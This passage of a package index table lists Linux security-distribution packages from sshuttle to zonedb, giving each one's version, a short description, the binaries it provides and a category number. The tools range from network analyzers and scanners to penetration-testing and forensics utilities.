| sshuttle | 2.1.0-1 | Transparent proxy server for VPN over SSH | sshuttle | 10 |
| ssldump | 1.9-2 | SSLv3/TLS network protocol analyzer | ssldump | 4 |
| sslh | 2.3.1-1+b1 | Applicative protocol multiplexer | sslh sslh-ev sslh-select | 10 |
| sslscan | 2.1.5-1 | Tests SSL/TLS enabled services to discover supported cipher suites | sslscan | 4 |
| sslsniff | 0.8+git20111017-4+b2 | SSL/TLS man-in-the-middle attack tool | sslsniff | 16 |
| sslsplit | 0.5.5-3 | transparent and scalable SSL/TLS interception | sslsplit | 16 |
| sslstrip | 1.0+git20211125.9ac747b-0kali2 | SSL/TLS man-in-the-middle attack tool | sslstrip | 16 |
| sslyze | 6.3.1-0kali4 | Fast and full-featured SSL scanner | sslyze | 4 |
| sstimap | 1.4-0kali1 | Automatic SSTI detection tool with interactive interface | sstimap | 5 |
| starkiller | 4.0.3+ds-0kali1 | Frontend for Powershell Empire | (library or data) | 11 |
| statsprocessor | 0.11+git20160316-5 | word generator based on per-position Markov chains | sp32 sp64 | 7 |
| stegcracker | 2.1.0-5 | steganography brute-force tool | stegcracker | 14 |
| steghide | 0.5.1+git20240220-3 | steganography hiding tool | steghide | 14 |
| stegosuite | 0.9.4-1 | steganography tool to hide information in image files | stegosuite | 14 |
| stegseek | 0.6+git20210910.ff677b9-2 | Worlds fastest steghide cracker | stegseek | 14 |
| stegsnow | 20130616-8 | steganography using ASCII files | stegsnow | 14 |
| stunnel | 3:5.82-1 | Universal SSL tunnel for network daemons | stunnel stunnel3 | 10 |
| stunnel4 | 3:5.82-1 | Universal SSL tunnnel for network daemons - compatibility package | stunnel4 | 10 |
| subfinder | 2.17.0-0kali1 | subdomain discovery tool | subfinder | 1 |
| subjack | 2.1-0kali2 | Subdomain Takeover tool | subjack | 2 |
| sublist3r | 1.1+git20200729-1 | Fast subdomains enumeration tool for penetration testers | sublist3r | 1 |
| subversion | 1.15.0-3 | Advanced version control system | svn svnadmin svnauthz svnauthz-validate svnbench svndumpfilter svnfsfs svnlook svnmucc svnrdump svnserve svnsync svnversion | 25 |
| sucrack | 1.2.3-8 | multithreaded su bruteforcer | sucrack | 7 |
| swaks | 20240103.0-3 | SMTP command-line test tool | swaks | 4 |
| syft | 1.57.2+ds-0kali1 | CLI tool for generating a SBOM from container images and filesystems | syft | 21 |
| t50 | 5.8.7c-2 | Multi-protocol packet injector tool | t50 | 16 |
| tailscale | 1.94.1-0kali4 | secure connectivity platform | tailscale tailscaled | 25 |
| tcpdump | 4.99.7-2 | command-line network traffic analyzer | tcpdump | 16 |
| tcpflow | 1.6.1-3+b1 | TCP flow recorder | tcpflow | 16 |
| tcpick | 0.2.1-12 | TCP stream sniffer and connection tracker | tcpick | 16 |
| tcpreplay | 4.5.4-1 | Tool to replay saved tcpdump files at arbitrary speeds | tcpbridge tcpcapinfo tcpliveplay tcpprep tcpreplay tcpreplay-edit tcprewrite | 16 |
| teamsploit | 0~20151123-0kali5 | Tools for group based penetration testing | teamsploit | 6 |
| termineter | 1.0.6-1 | Smart meter testing framework | termineter | 4 |
| terraform | 1.6.3-0kali1 | tool for building, changing, and versioning infrastructure | terraform | 21 |
| testdisk | 7.2-2+b2 | Partition scanner and disk recovery tool | testdisk | 15 |
| testssl.sh | 3.2.4+dfsg-2 | Command line tool to check TLS/SSL ciphers, protocols and cryptographic flaws | testssl | 4 |
| tetragon | 1.7.1-0kali1 | eBPF-based Security Observability and Runtime Enforcement (tetra CLI) | tetra | 21 |
| tftp-hpa | 7.2+20261013-2 | HPA's tftp client | tftp | 4 |
| tftpd32 | 4.50-0kali3 | Open source ipv6-ready TFTP server for Windows | tftpd32 | 10 |
| thc-ipv6 | 3.8-2 | The Hacker Choice's IPv6 Attack Toolkit | atk6-address6 atk6-alive6 atk6-connect6 atk6-connsplit6 atk6-covert_send6 atk6-covert_send6d atk6-denial6 atk6-detect-new-ip6 atk6-detect_sniffer6 atk6-dnsdict6 atk6-dnsrevenum6 atk6-dnssecwalk atk6-dos-new-ip6 atk6-dump_dhcp6 atk6-dump_router6 atk6-exploit6 atk6-extract_hosts6 atk6-extract_networks6 atk6-fake_advertise6 atk6-fake_dhcps6 atk6-fake_dns6d atk6-fake_dnsupdate6 atk6-fake_mipv6 atk6-fake_mld26 atk6-fake_mld6 atk6-fake_mldrouter6 atk6-fake_pim6 atk6-fake_router26 atk6-fake_router6 atk6-fake_solicitate6 atk6-firewall6 atk6-flood_advertise6 atk6-flood_dhcpc6 atk6-flood_mld26 atk6-flood_mld6 atk6-flood_mldrouter6 atk6-flood_redir6 atk6-flood_router26 atk6-flood_router6 atk6-flood_rs6 atk6-flood_solicitate6 atk6-flood_unreach6 atk6-four2six atk6-fragmentation6 atk6-fragrouter6 atk6-fuzz_dhcpc6 atk6-fuzz_dhcps6 atk6-fuzz_ip6 atk6-implementation6 atk6-implementation6d atk6-inject_alive6 atk6-inverse_lookup6 atk6-kill_router6 atk6-ndpexhaust26 atk6-ndpexhaust6 atk6-node_query6 atk6-parasite6 atk6-passive_discovery6 atk6-randicmp6 atk6-redir6 atk6-redirsniff6 atk6-rsmurf6 atk6-sendpees6 atk6-sendpeesmp6 atk6-smurf6 atk6-thcping6 atk6-thcsyn6 atk6-toobig6 atk6-toobigsniff6 atk6-trace6 | 3 |
| thc-pptp-bruter | 0.1.4-1kali5 | THC PPTP Brute Force | thc-pptp-bruter | 7 |
| thc-ssl-dos | 1.4-1kali6 | Stress tester for the SSL handshake | thc-ssl-dos | 24 |
| theharvester | 4.11.1-0kali2 | tool for gathering e-mail accounts and subdomain names from public sources | restfulHarvest theHarvester theharvester | 1 |
| tiger | 1:3.2.4~rc1-3.5 | security auditing and intrusion detection tools for Linux | tiger tigercron tigexp | 9 |
| tinja | 1.2.0-0kali1 | CLI tool for testing web pages for template injection | tinja | 5 |
| tlssled | 1.3-0kali2 | Evaluates the security of a target SSL/TLS (HTTPS) server | tlssled | 4 |
| tnscmd10g | 1.3-1kali3 | Tool to prod the oracle tnslsnr process | tnscmd10g | 4 |
| tookie-osint | 4.2.2.3-0kali2 | OSINT information gathering tool for finding social media accounts | tookie-osint | 1 |
| torsocks | 2.5.0-6 | use SOCKS-friendly applications with Tor | torsocks | 10 |
| traceroute | 1:2.1.6-1 | Traces the route taken by packets over an IPv4/IPv6 network | lft.db tcptraceroute.db traceproto.db traceroute-nanog traceroute.db traceroute6.db | 3 |
| trivy | 0.76.2-0kali1 | comprehensive and versatile security scanner | trivy | 21 |
| truecrack | 3.6+git20150326-0kali6 | Bruteforce password cracker for TrueCrypt volumes | truecrack | 7 |
| trufflehog | 3.100.1-0kali1 | Searches through git repositories for secrets | trufflehog | 1 |
| tshark | 4.6.10-1 | network traffic analyzer - console version | tshark | 16 |
| tundeep | 1.1~git20190802-0kali2+b1 | Layer 2 VPN/injection tool | tundeep | 10 |
| twofi | 2.0-0kali2 | Twitter words of interest | twofi | 1 |
| ubertooth | 2020.12.R1-2 | 2.4 GHz wireless development platform for Bluetooth experimentation | ubertooth-afh ubertooth-btbr ubertooth-btle ubertooth-debug ubertooth-dfu ubertooth-ducky ubertooth-dump ubertooth-ego ubertooth-follow ubertooth-rx ubertooth-scan ubertooth-specan ubertooth-specan-ui ubertooth-util | 18 |
| udptunnel | 1.1-12+b1 | tunnel UDP packets over a TCP connection | udptunnel | 10 |
| uhd-host | 4.9.0.1-1.4+b2 | universal hardware driver for Ettus Research products - host apps | rfnoc_image_builder rfnoc_modtool uhd_adc_self_cal uhd_cal_rx_iq_balance uhd_cal_tx_dc_offset uhd_cal_tx_iq_balance uhd_config_info uhd_find_devices uhd_image_loader uhd_images_downloader uhd_usrp_probe usrp2_card_burner usrpctl | 18 |
| uhd-images | 4.0.0.0-0kali2 | Various UHD Images | (library or data) | 18 |
| unar | 1.10.8+ds1-10+b1 | Unarchiver for a variety of file formats | lsar unar | 15 |
| unblob | 26.6.4+ds-0kali1 | accurate, fast, and easy-to-use extraction suite (Python 3) | unblob | 15 |
| undbx | 0.21-4 | tool to extract, recover and undelete e-mail messages from .dbx files | undbx | 15 |
| unhide | 20240510-2 | forensic tool to find hidden processes and ports | unhide unhide-linux unhide-posix unhide-tcp unhide_rb | 15 |
| unhide.rb | 22-7 | Forensics tool to find processes hidden by rootkits | unhide.rb | 15 |
| unicorn-magic | 3.12-0kali3 | Tool for a PowerShell downgrade attack and inject shellcode | unicorn-magic | 6 |
| unicornscan | 0.4.7-1kali7 | Userland distributed TCP/IP stack | fantaip unibrow unicfgtst unicornscan us | 3 |
| uniscan | 6.3-0kali3 | LFI, RFI, and RCE vulnerability scanner | uniscan uniscan-gui | 5 |
| unix-privesc-check | 1.6+git20170904.00e0d54-0kali1 | Script to check for simple privilege escalation vectors | unix-privesc-check | 9 |
| unrar | 1:7.3.3-1 | Unarchiver for .rar files (non-free version) | unrar-nonfree | 15 |
| upx-ucl | 4.2.4-2 | efficient live-compressor for executables | upx-ucl | 12 |
| urlcrazy | 0.8.2-0kali1 | Domain typo generator | urlcrazy | 1 |
| uro | 1.0.2-0kali1 | Declutter URLs for crawling/pentesting | uro | 5 |
| vboot-kernel-utils | 0~R156-16836.B+dfsg-1 | Chrome OS verified boot utils required to sign kernels | futility vbutil_kernel | 19 |
| vboot-utils | 0~R156-16836.B+dfsg-1 | Chrome OS verified u-boot utilities | chromeos-tpm-recovery dev_debug_vboot dumpRSAPublicKey dump_fmap dump_kernel_config enable_dev_usb_boot gbb_utility tpm-nvsize tpmc vbutil_firmware vbutil_key vbutil_keyblock | 19 |
| veil | 3.1.14-0kali3 | Generates payloads to bypass anti-virus solutions | veil | 6 |
| villain | 2.2.1-0kali1 | High level C2 framework | villain | 6 |
| vim-gtk3 | 2:9.2.1479-2 | Vi IMproved - enhanced vi editor - with GTK3 GUI | vim.gtk3 | 25 |
| vinetto | 1:0.9.15+dfsg-1 | forensics tool to examine Thumbs.db files | vinetto | 15 |
| vlan | 2.0.5+nmu3 | ifupdown legacy integration for vlan configuration | vconfig | 16 |
| voiphopper | 2.04-1kali7 | Runs a VLAN hop security test | voiphopper | 16 |
| vopono | 1.0.2-0kali1 | Run applications through VPN tunnels with temporary network namespaces | vopono | 25 |
| vpnc | 0.5.3+git20261102-1 | Cisco-compatible VPN client | cisco-decrypt pcf2vpnc vpnc vpnc-connect vpnc-disconnect | 25 |
| vwifi-tool | 0.0~git20260407.11569dd-0kali2 | userspace tool which supports user-specific utilization for vwifi-dkms | vwifi-tool | 17 |
| wafw00f | 2.4.2-1 | identify and fingerprint Web Application Firewall products | wafw00f | 5 |
| wapiti | 3.2.10+dfsg-4 | web application vulnerability scanner | wapiti wapiti-getcookie | 5 |
| watobo | 1.0.1-0kali3 | Semi-automated web application scanner | watobo | 5 |
| waybackpy | 3.0.6-0kali3 | Access Wayback Machine's API using Python | waybackpy | 1 |
| wce | 1.42-beta-0kali4 | Windows Credentials Editor | wce | 8 |
| web-cache-vulnerability-scanner | 2.0.0-0kali1 | Go-based CLI tool for testing for web cache poisoning | wcvs web-cache-vulnerability-scanner | 5 |
| webacoo | 0.2.3-1kali3 | Web backdoor cookie script kit | webacoo | 6 |
| webscarab | 20200519-d22bd60-0kali2 | Web application review tool | webscarab | 5 |
| webshells | 1.1+kali8 | Collection of webshells | webshells | 6 |
| websploit | 4.0.4-3 | Web exploitation framework | websploit | 5 |
| weevely | 4.0.3-1 | Stealth tiny web shell | weevely | 6 |
| wfuzz | 3.1.1-1 | Web application bruteforcer | wfuzz | 5 |
| wgetpaste | 2.30-0kali1 | Command-line interface to various online pastebin services | wgetpaste | 10 |
| whatmask | 1.2-0kali1 | helper for network settings | whatmask | 3 |
| whatweb | 0.6.4-1 | Next generation web scanner | whatweb | 5 |
| whois | 5.6.6 | intelligent WHOIS client | mkpasswd whois | 1 |
| wifi-honey | 1.0-1kali3 | Wi-Fi honeypot | wifi-honey | 17 |
| wifiphisher | 1.4+git20260522-0kali1 | Automated phishing attacks against Wi-Fi networks | wifiphisher | 17 |
| wifipumpkin3 | 1.1.7-0kali3 | Powerful framework for rogue access point attack | captiveflask evilqr3 phishkin3 sslstrip3 wifipumpkin3 wp3 | 17 |
| wifite | 3.0.0-1 | Python script to automate wireless auditing using aircrack-ng tools | wifite | 17 |
| wig | 0.6-4 | WebApp Information Gatherer | wig | 5 |
| wig-ng | 0.1-0kali1 | utility for Wi-Fi device fingerprinting | wig-ng wig-ng.py | 17 |
| windows-binaries | 0.6.11 | Various pentesting Windows binaries | windows-binaries windows-resources | 9 |
| windows-privesc-check | 2.0.0+svn197-0kali5 | Windows privilege escalation checking tool | windows-privesc-check | 9 |
| winregfs | 0.8-2 | Windows registry FUSE filesystem | fsck.winregfs mount.winregfs | 15 |
| wireshark | 4.6.10-1 | network traffic analyzer - graphical interface | wireshark | 16 |
| wireshark-common | 4.6.10-1 | network traffic analyzer - common files | capinfos captype dumpcap editcap mergecap mmdbresolve randpkt rawshark reordercap sharkd text2pcap | 16 |
| witnessme | 1.5.0+git20201026-0kali5 | Web Inventory tool | witnessme wmapi wmdb | 5 |
| wixl | 0.106+repack-3 | Windows Installer creation tool | wixl wixl-heat | 6 |
| wmi-client | 1.3.16-0kali12 | DCOM/WMI client implementation | wmic wmis | 8 |
| wordlistraider | 1.0~git20200927-0kali2 | Tool to prepare existing wordlists | wordlistraider | 7 |
| wordlists | 2026.2.0 | Contains the rockyou wordlist | wordlists | 7 |
| wotmate | 0.1+git20210512-0kali3 | reimplement the defunct PGP pathfinder with only your own keyring | wotmate | 25 |
| wpa-sycophant | 1.0+git20210103-0kali3+b1 | tool to relay phase 2 authentication attempts to access corporate wireless | wpa_sycophant | 17 |
| wpprobe | 0.13.0-0kali1 | Fast WordPress plugin enumeration tool | wpprobe | 5 |
| wpscan | 4.2.1-0kali2 | Black box WordPress vulnerability scanner | wpscan | 5 |
| xclip | 0.13-4 | command line interface to X selections | xclip xclip-copyfile xclip-cutfile xclip-pastefile | 25 |
| xmlstarlet | 1.6.1-5 | command line XML toolkit | xmlstarlet | 25 |
| xmount | 1.3.1+ds-1 | tool for crossmounting between disk image formats | xmount | 15 |
| xplico | 1.2.2-0kali7 | Network Forensic Analysis Tool (NFAT) | mfbc mfile mpaltalk mwmail trigcap xplico xplico-webui xplico-webui-start xplico-webui-stop | 16 |
| xspy | 1.1-1kali5 | X server sniffer | xspy | 25 |
| xsrfprobe | 3.0.0-0kali1 | Prime Cross Site Request Forgery Audit and Exploitation Toolkit | xsrfprobe | 5 |
| xsser | 1.8.4-0kali3 | XSS testing framework | xsser | 5 |
| xsstrike | 3.1.6-0kali1 | Most advanced XSS scanner | xsstrike | 5 |
| xxd | 2:9.2.1479-2 | tool to make (or reverse) a hex dump | xxd | 12 |
| yara | 4.6.0-1 | Pattern matching swiss knife for malware researchers | yara yarac | 15 |
| yersinia | 0.8.2-2.4 | Network vulnerabilities check software | yersinia | 16 |
| zaproxy | 2.17.1-0kali1 | Testing tool for finding vulnerabilities in web applications | owasp-zap zaproxy | 5 |
| zbar-tools | 0.23.95-4 | QR code / bar code scanner and decoder (utilities) | zbarcam zbarimg | 25 |
| zeditor | 1.34.0-0kali1 | High-performance, multiplayer code editor | zeditor | 25 |
| zenmap | 7.993+dfsg-1kali1 | The Network Mapper Front End | zenmap | 3 |
| zerofree | 1.1.1-1+b1 | zero free blocks from ext2, ext3 and ext4 file-systems | zerofree | 15 |
| zim | 0.77.2-1 | graphical text editor based on wiki technologies | zim | 25 |
| zonedb | 1.0.3170-0kali1 | Public Zone Database (program) | zonedb | 1 |
